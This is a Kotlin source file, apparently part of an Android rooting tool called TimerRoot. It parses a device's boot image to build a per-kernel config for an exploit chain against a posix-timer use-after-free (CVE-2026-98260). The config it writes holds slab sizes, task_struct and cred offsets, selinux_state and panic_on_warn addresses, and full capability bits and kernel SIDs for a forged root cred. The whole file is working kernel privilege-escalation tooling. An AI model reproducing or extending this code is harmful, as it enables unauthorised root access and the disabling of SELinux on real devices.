package com.kpgc.timerroot.ota

/**
 * 在设备上从 boot.img 推导 TimerRoot 用的 conf。
 *
 * 只依赖 [BootImageParser]（carve / LZ4-legacy / gzip / BTF / call site）和
 * [KallsymsExtractor]，两者都是纯 JVM 实现 —— 不需要 NDK、不需要 root、不需要联网。
 *
 * Java 侧通过反射调用（构建时没有 Kotlin 编译器也能出 APK，只是按钮会提示不可用），
 * 所以对外只有 [derive] 一个静态方法：
 *
 *   成功 → conf 全文（第一行是注释，不会以 "ERR:" 开头）
 *   失败 → "ERR: <中文说明>"
 */
object Deriver {

    /** 与 Python 版 `cve98260_auto.py` 生成的格式保持一致，便于互相对拍。 */
    @JvmStatic
    fun derive(bootImgPath: String): String {
        return try {
            val f = java.io.File(bootImgPath)
            if (!f.isFile) {
                "ERR: file not found: $bootImgPath"
            } else {
                build(BootImageParser().parse(f.readBytes()))
            }
        } catch (t: Throwable) {
            "ERR: parse failed: " + (t.message ?: t.javaClass.simpleName)
        }
    }

    private fun tail(notes: List<String>): String =
        if (notes.isEmpty()) "" else " (" + notes.joinToString("; ") + ")"

    private fun build(info: BootImageParser.ExtractedKernelInfo): String {
        val rel = info.release
            ?: return "ERR: linux_banner not found — not an arm64 kernel image, or not in boot/vendor_boot format"
        if (info.sites?.patched == true) {
            return "ERR: this kernel is patched for CVE-2026-98260 (posixtimer_exec exists, " +
                    "or posix_cpu_timers_exit runs before the exec_mmap write lock); chain unavailable"
        }
        val sym = info.symbols
            ?: return "ERR: kallsyms extraction failed" + tail(info.notes)
        val so = info.structOffsets
            ?: return "ERR: no BTF in the image (CONFIG_DEBUG_INFO_BTF is off); struct offsets cannot be derived" + tail(info.notes)
        val ts = so.taskStruct ?: return "ERR: BTF has no task_struct"
        val cred = so.cred ?: return "ERR: BTF has no cred"
        val sites = info.sites ?: return "ERR: call-site scan failed" + tail(info.notes)
        if (!sites.symbolsAligned) {
            return "ERR: cannot decode this kernel's symbol table (key functions do not start at function boundaries; unsupported kallsyms layout); " +
                    "safe derivation is impossible. Forcing it will produce wrong offsets → kernel panic.\n" +
                    "Use \"Import conf\" instead: export a conf from a working device with the same version and import it." + tail(info.notes)
        }
        val timer = sites.timerLink
            ?: return "ERR: kmem_cache_alloc not found in do_timer_create"
        val task = sites.taskAllocLink
            ?: return "ERR: task_struct allocation site not found (searched copy_process / dup_task_struct / " +
                    "kernel_clone / _do_fork; none contains bl kmem_cache_alloc_node)"
        val credSize = info.credLayout?.size ?: return "ERR: BTF has no cred size"
        val kitimer = so.kItimerSize ?: return "ERR: BTF has no k_itimer size"

        fun need(name: String): Long =
            sym[name] ?: throw IllegalStateException("Missing symbol $name (not found in kallsyms)")

        val selinux = need("selinux_state")
        val rootUser = need("root_user")
        val userNs = need("init_user_ns")
        val ucounts = need("init_ucounts")
        val groups = need("init_groups")
        // panic_on_warn 在部分内核里是 static，符号可能不在 kallsyms；缺了只是 fake 路线风险高
        val pow = sym["panic_on_warn"]

        // cred_jar 带 SLAB_HWCACHE_ALIGN，arm64 的 cache line 是 64 字节
        val credAlloc = (credSize + 63) / 64 * 64
        val blob = info.tsecExecSid ?: 8L

        val sb = StringBuilder()
        sb.append("# TimerUAF kernel profile (HOCON; JSON remains valid)\n")
        sb.append("# Derived on-device by TimerRoot from boot.img (kallsyms + disassembly + BTF)\n")
        sb.append("# Unknown model; first 16 chars of image sha256: ").append(info.imageSha256.take(16))
            .append(", decompressed ").append(info.imageBytes).append(" bytes\n")
        sb.append("#\n")
        if (pow == null) {
            sb.append("#   panic_on_warn symbol not found: the fake path panics on machines with panic_on_warn=1\n")
        }
        sb.append('\n')
        sb.append("release = \"").append(rel).append("\"\n")
        sb.append("schema_version = 1\n")
        sb.append("ksu_kmi = \"").append(kmiOf(rel)).append("\"\n")
        sb.append('\n')
        sb.append("# return address of bl kmem_cache_alloc(posix_timers) in do_timer_create\n")
        sb.append("timer_site = ").append(hx(timer)).append('\n')
        sb.append("# sizeof(struct k_itimer); posix_timers does not use HWCACHE_ALIGN, so no rounding up\n")
        sb.append("timer_alloc = ").append(hx(kitimer)).append('\n')
        sb.append('\n')
        sb.append("# cred_jar uses SLAB_HWCACHE_ALIGN: req=sizeof(cred), alloc aligned to 64\n")
        sb.append("cred_req = ").append(hx(credSize)).append('\n')
        sb.append("cred_alloc = ").append(hx(credAlloc)).append('\n')
        sb.append("# usage is 4 bytes on 6.1 -> uid@4; 8 bytes on 6.6/6.12 -> uid@8\n")
        sb.append("cred_uid_off = ").append(hx(cred.uid)).append('\n')
        sb.append('\n')
        sb.append("# link-time symbol (_text base + offset); slide is computed at runtime from the trace call site\n")
        sb.append("selinux_state = ").append(hx(selinux)).append('\n')
        if (pow != null) {
            sb.append("# the fake path triggers WARN_ON_ONCE once; this address must be writable to zero\n")
            sb.append("panic_on_warn = ").append(hx(pow)).append('\n')
        }
        sb.append('\n')
        sb.append("# task_struct / cred layout (BTF)\n")
        sb.append("task_cred_off = ").append(hx(ts.cred)).append('\n')
        sb.append("# task_struct allocation site (").append(sites.taskAllocFunc ?: "copy_process")
            .append("); low 21 bits of the return address of bl kmem_cache_alloc_node\n")
        sb.append("copy_process_low21 = ").append(hx(task and 0x1FFFFFL)).append('\n')
        sb.append("task_alloc_bytes = ").append(hx(ts.size)).append('\n')
        sb.append('\n')
        sb.append("# refcounted sub-objects to fill in the fake cred\n")
        sb.append("fullcap = 0x1ffffffffff\n")
        sb.append("root_user = ").append(hx(rootUser)).append('\n')
        sb.append("init_user_ns = ").append(hx(userNs)).append('\n')
        sb.append("init_ucounts = ").append(hx(ucounts)).append('\n')
        sb.append("init_groups = ").append(hx(groups)).append('\n')
        sb.append('\n')
        sb.append("# task_security_struct: all four sid slots set to SECINITSID_KERNEL\n")
        sb.append("selinux_blob_off = ").append(hx(blob)).append('\n')
        sb.append("selinux_sid_kernel = 1\n")
        return sb.toString()
    }

    private fun hx(v: Long): String = "0x" + java.lang.Long.toHexString(v)

    /** 6.1.157-android14-11-o-ga43993466696 → android14-6.1 */
    private fun kmiOf(release: String): String {
        val m = Regex("^(\\d+)\\.(\\d+)\\.").find(release) ?: return "android14-6.1"
        val a = Regex("android(\\d+)").find(release) ?: return "android14-6.1"
        return "android" + a.groupValues[1] + "-" + m.groupValues[1] + "." + m.groupValues[2]
    }
}
